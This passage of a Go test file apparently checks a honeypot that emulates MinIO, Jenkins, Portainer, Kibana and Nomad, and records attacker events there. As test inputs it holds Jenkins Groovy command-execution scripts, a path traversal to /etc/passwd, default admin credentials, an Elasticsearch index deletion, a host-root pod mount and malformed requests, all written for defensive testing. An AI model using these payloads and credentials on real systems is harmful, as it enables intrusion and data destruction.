	if e, _ := n.Find(containerRun); !tagged(e, "container-escape") {
		t.Errorf("%+v", e)
	}
	id := web.Str(n.JSON(200, "GET", "/v1/job/j/allocations", ""), "0", "ID")
	logs := ""
	for end := time.Now().Add(raced.Limit(5 * time.Second)); logs == "" && time.Now().Before(end); time.Sleep(time.Millisecond) { // it runs beside the answer
		_, logs = n.Do("GET", "/v1/client/fs/logs/"+id+"?plain=true&type=stdout&task=x", "")
	}
	if logs != "root\n" {
		t.Errorf("%q", logs)
	}
}

// between is the first text between two others that ends in a third.
func between(s, from, to, end string) string {
	for {
		_, rest, ok := strings.Cut(s, from)
		if !ok {
			return ""
		}
		x, _, _ := strings.Cut(rest, to)
		if s = rest; strings.HasSuffix(x, end) {
			return x
		}
	}
}

func TestMinIO(t *testing.T) {
	const auth = "Authorization: AWS4-HMAC-SHA256 Credential=minioadmin/20261224/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=00"
	w := webtest.New(t, "minio")
	res, b := w.Do("GET", "/", "")
	has(t, "refusal", b, "<RequestId>"+res.Header.Get("X-Amz-Request-Id")+"</RequestId>")
	_, b = w.Do("GET", "/", "", auth)
	has(t, "buckets", b, "<Name>models</Name>")
	if e, ok := w.Find(event.Command); !ok || e.Data["access_key"] != "minioadmin" {
		t.Errorf("%+v", e)
	}
	_, b = w.Do("GET", "/backups?list-type=2&prefix=env/", "", auth)
	has(t, "objects", b, "<Key>env/mlflow.env</Key>")
	_, b = w.Do("GET", "/backups?policy", "", auth)
	has(t, "a policy", b, "<Code>NoSuchBucketPolicy</Code>")
	if res, _ := w.Do("PUT", "/models/x/run.sh", "5;chunk-signature=0\r\nhello\r\n0;chunk-signature=0\r\n\r\n", auth, "X-Amz-Content-Sha256: STREAMING-AWS4-HMAC-SHA256-PAYLOAD"); res.StatusCode != http.StatusOK || res.Header.Get("Etag") != `"5d41402abc4b2a76b9719d911017c592"` {
		t.Fatal(res.Status, res.Header)
	}
	if _, b := w.Do("GET", "/models/x/run.sh", "", auth); b != "hello" {
		t.Errorf("%q", b)
	}
	w.Do("PUT", "/models/../../../etc/passwd", "gone", auth)
	has(t, "seen from the shell", inShell(w, "cat /raid/minio/models/x/run.sh; head -1 /etc/passwd"), "hello", "root:x:0:0")
	_, b = w.Do("GET", "/datasets?list-type=2&max-keys=3", "", auth)
	shard := between(b, "<Key>", "</Key>", ".bin")
	size := between(b[strings.Index(b, "<Key>"+shard):], "<Size>", "</Size>", "")
	if raw := w.Raw("HEAD /datasets/" + shard + " HTTP/1.1\r\nHost: x\r\n" + auth + "\r\nConnection: close\r\n\r\n"); !strings.HasPrefix(raw, "HTTP/1.1 200 OK\r\nAccept-Ranges: bytes\r\nContent-Length: "+size+"\r\n") || !strings.HasSuffix(raw, "\r\n\r\n") {
		t.Errorf("%s %s %q", shard, size, raw)
	}
	// The big ones are the files of the machine, and any part of them can be had.
	_, piece := w.Do("GET", "/datasets/"+shard, "", auth, "Range: bytes=1000000000-1000004095")
	if len(piece) != 4096 || !strings.HasPrefix(inShell(w, "f=$(ls /raid/*/"+shard+"); tail -c +1000000001 $f | head -c 4096 | md5sum"), fmt.Sprintf("%x", md5.Sum([]byte(piece)))) { //nolint:gosec // no secret
		t.Errorf("%d bytes of %s", len(piece), shard)
	}
	if res, _ := w.Do("GET", "/datasets/"+shard, "", auth, "Range: bytes=1000000000000000-"); res.StatusCode != http.StatusRequestedRangeNotSatisfiable {
		t.Error(res.Status)
	}
	// Clients compare what they get with the tag, and give up on a file that does not fit it.
	for _, bucket := range []string{"backups", "models"} {
		_, list := w.Do("GET", "/"+bucket+"?list-type=2", "", auth)
		whole := 0
		for _, x := range strings.Split(list, "<Contents>")[1:] {
			key, tag := between(x, "<Key>", "</Key>", ""), between(x, "&#34;", "&#34;", "")
			if n, _ := strconv.ParseInt(between(x, "<Size>", "</Size>", ""), 10, 64); n > 16<<20 {
				if !strings.Contains(tag, "-") {
					t.Errorf("%s of %d bytes was sent in one piece: %s", key, n, tag)
				}
				continue
			}
			whole++
			if res, b := w.Do("GET", "/"+bucket+"/"+key, "", auth); fmt.Sprintf("%x", md5.Sum([]byte(b))) != tag || res.Header.Get("Etag") != `"`+tag+`"` { //nolint:gosec // no secret
				t.Errorf("%s has the tags %s and %s", key, tag, res.Header.Get("Etag"))
			}
		}
		if whole < 2 {
			t.Errorf("%d small ones in %s", whole, bucket)
		}
	}
	w.Do("DELETE", "/backups/env/mlflow.env", "", auth)
	if res, _ := w.Do("GET", "/backups/env/mlflow.env", "", auth); res.StatusCode != http.StatusNotFound {
		t.Error("the deleted object is still there")
	}
	_, b = w.Do("POST", "/minio/bootstrap/v1/verify", "")
	has(t, "environment", b, world.Bait(w.Deps.Machine).S3Secret)
	d2 := w.Deps
	d2.Options = map[string]string{"console": "true"}
	c := webtest.With(t, "minio", d2)
	if res, _ := c.Do("POST", "/api/v1/login", `{"accessKey":"a","secretKey":"b"}`); res.StatusCode != http.StatusNoContent {
		t.Error(res.Status)
	}
	if e, ok := c.Find(event.Login); !ok || e.User != "a" || e.Password != "b" {
		t.Errorf("%+v", e)
	}
}

func TestJenkins(t *testing.T) {
	w := webtest.New(t, "jenkins")
	for src, want := range map[string]string{
		`println "id".execute().text`:                                               "uid=0(root)",
		`def cmd = ["/bin/sh","-c","echo a b"].execute(); println cmd.text`:         "a b\n",
		`def c = 'whoami'; def p = c.execute(); println(p.text)`:                    "root\n",
		`Runtime.getRuntime().exec("touch /tmp/x")`:                                 "Result: Process[pid=",
		`println(new ProcessBuilder('sh','-c','echo pb').start().inputStream.text)`: "pb\n",
		`println "hello"`: "hello\n",
		"def sout = new StringBuilder(); def proc = '''echo three'''.execute(); proc.consumeProcessOutput(sout, sout); println sout": "three\n",
	} {
		_, b := w.Do("POST", "/scriptText", "script="+strings.ReplaceAll(strings.ReplaceAll(src, "+", "%2B"), " ", "+"), "Content-Type: application/x-www-form-urlencoded")
		has(t, src, b, want)
	}
	w.Do("POST", "/createItem?name=j", "<project><builders><hudson.tasks.Shell><command>echo &quot;in a job&quot;</command></hudson.tasks.Shell></builders></project>")
	w.Do("POST", "/job/j/build", "")
	_, b := w.Do("GET", "/job/j/1/consoleText", "")
	has(t, "console", b, "in a job", "Finished: SUCCESS")
	w.Do("POST", "/j_spring_security_check", "j_username=admin&j_password=jenkins")
	if e, ok := w.Find(event.Login); !ok || e.Password != "jenkins" {
		t.Errorf("%+v", e)
	}
}

func TestGateways(t *testing.T) {
	p := webtest.New(t, "portainer")
	token := web.Str(p.JSON(200, "POST", "/api/auth", `{"username":"admin","password":"portainer"}`), "jwt")
	if token == "" {
		t.Error("no token")
	}
	_, b := p.Do("GET", "/api/endpoints/1/docker/containers/json", "", "Authorization: Bearer "+token)
	has(t, "docker behind portainer", b, "dcgm-exporter")
	k := webtest.New(t, "kibana")
	_, b = k.Do("POST", "/api/console/proxy?path=_cat/indices%3Fv&method=GET", "")
	has(t, "elasticsearch behind kibana", b, "health status index")
	k.JSON(200, "POST", "/api/console/proxy?path=%2F"+k.Deps.Machine.Story.Name(story.Index, "users")+"&method=DELETE", "")
	a := webtest.New(t, "argocd")
	a.JSON(200, "POST", "/api/v1/session", `{"username":"admin","password":"p"}`)
	if e, ok := a.Find(event.Login); !ok || e.Password != "p" {
		t.Errorf("%+v", e)
	}
}

// Rubbish must be answered or dropped, never crash a service, and be recorded.
func TestHostile(t *testing.T) {
	deep := strings.Repeat(`{"a":[`, 5000)
	for _, name := range []string{"docker", "registry", "kube-apiserver", "kubelet", "etcd", "elasticsearch", "kibana", "prometheus", "grafana", "consul", "vault", "nomad", "minio", "jenkins", "argocd", "portainer", "argo-workflows", "ingress-nginx"} {
		w := webtest.New(t, name)
		for _, p := range []string{"/containers/create", "/apis/apps/v1/namespaces/x/daemonsets", "/v3/kv/put", "/_bulk", "/x/_doc", "/v1/jobs", "/v1/agent/service/register", "/v2/a/manifests/b", "/build", "/scriptText", "/api/v1/session"} {
			for _, body := range []string{deep, "\xff\xfe\x00\x01", `{"Image":7,"HostConfig":[],"Cmd":{"a":1},"spec":{"containers":[null,3]},"Job":[],"key":"====","metadata":{"name":["x"]}}`, `null`, `[]`} {
				w.Do("POST", p, body)
				for _, e := range w.Events {
					if e.Kind == event.Internal {
						t.Fatalf("%s %s %.40q: %v", name, p, body, e.Data)
					}
				}
			}
		}
		w.Raw("\x00\x01\x02\x03\r\n\r\n")
		w.Raw("GET / HTTP/1.1\r\nHost: x\r\nContent-Length: 99999999999999999999\r\n\r\n")
		w.Raw("GET /" + strings.Repeat("%2e%2e/", 900) + " HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
		for _, e := range w.Events {
			if e.Kind == event.Internal {
				t.Fatalf("%s: %v", name, e.Data)
			}
		}
	}
}

func FuzzAWSChunks(f *testing.F) {
	f.Add([]byte("5;chunk-signature=0\r\nhello\r\n0;x\r\n\r\n"))
	f.Add([]byte("7fffffff\r\nab"))
	f.Fuzz(func(t *testing.T, b []byte) {
		if out, err := awsChunks(b); err == nil && len(out) > len(b) {
			t.Errorf("%d bytes out of %d", len(out), len(b))
		}
	})
}

func FuzzJavaCommands(f *testing.F) {
	f.Add(`def c = ["sh","-c","id"]; println c.execute().text`)
	f.Add(`Runtime.getRuntime().exec(new String[]{"a","b"})`)
	f.Add("'''x'''.execute()")
	f.Fuzz(func(t *testing.T, s string) {
		if n := len(javaCommands(s)); n > 16 {
			t.Errorf("%d commands", n)
		}
	})
}

func FuzzFrames(f *testing.F) {
	f.Add("\x01\x00\x00\x00\x00\x00\x00\x02hi", "1")
	f.Add("\x01\x00\x00\x00\xff\xff\xff\xff", "12")
	f.Fuzz(func(_ *testing.T, s, which string) { unframe(choose(s, false, which)) })
}

func FuzzWorkload(f *testing.F) {
	f.Add([]byte(`{"spec":{"volumes":[{"name":"h","hostPath":{"path":"/"}}],"containers":[{"command":["a"],"volumeMounts":[{"name":"h","mountPath":"/h"}]}]}}`))
	f.Fuzz(func(_ *testing.T, b []byte) {
		v, err := web.Parse(b)
		if err == nil {
			workload(box.Object{Kind: "pods", Body: b}, cluster.PodSpec(v))
			escapes(v)
		}
	})
}

func FuzzUntar(f *testing.F) {
	var b bytes.Buffer
	w := tar.NewWriter(&b)
	_ = w.WriteHeader(&tar.Header{Name: "a", Size: 1, Mode: 0o600})
	_, _ = w.Write([]byte("x"))
	_ = w.Close()
	f.Add(b.Bytes())
	f.Fuzz(func(t *testing.T, b []byte) {
		n := 0
		_ = untar(b, func(_ *tar.Header, d []byte) { n += len(d) })
		if n > 2<<20 {
			t.Errorf("%d bytes", n)
		}
	})
}
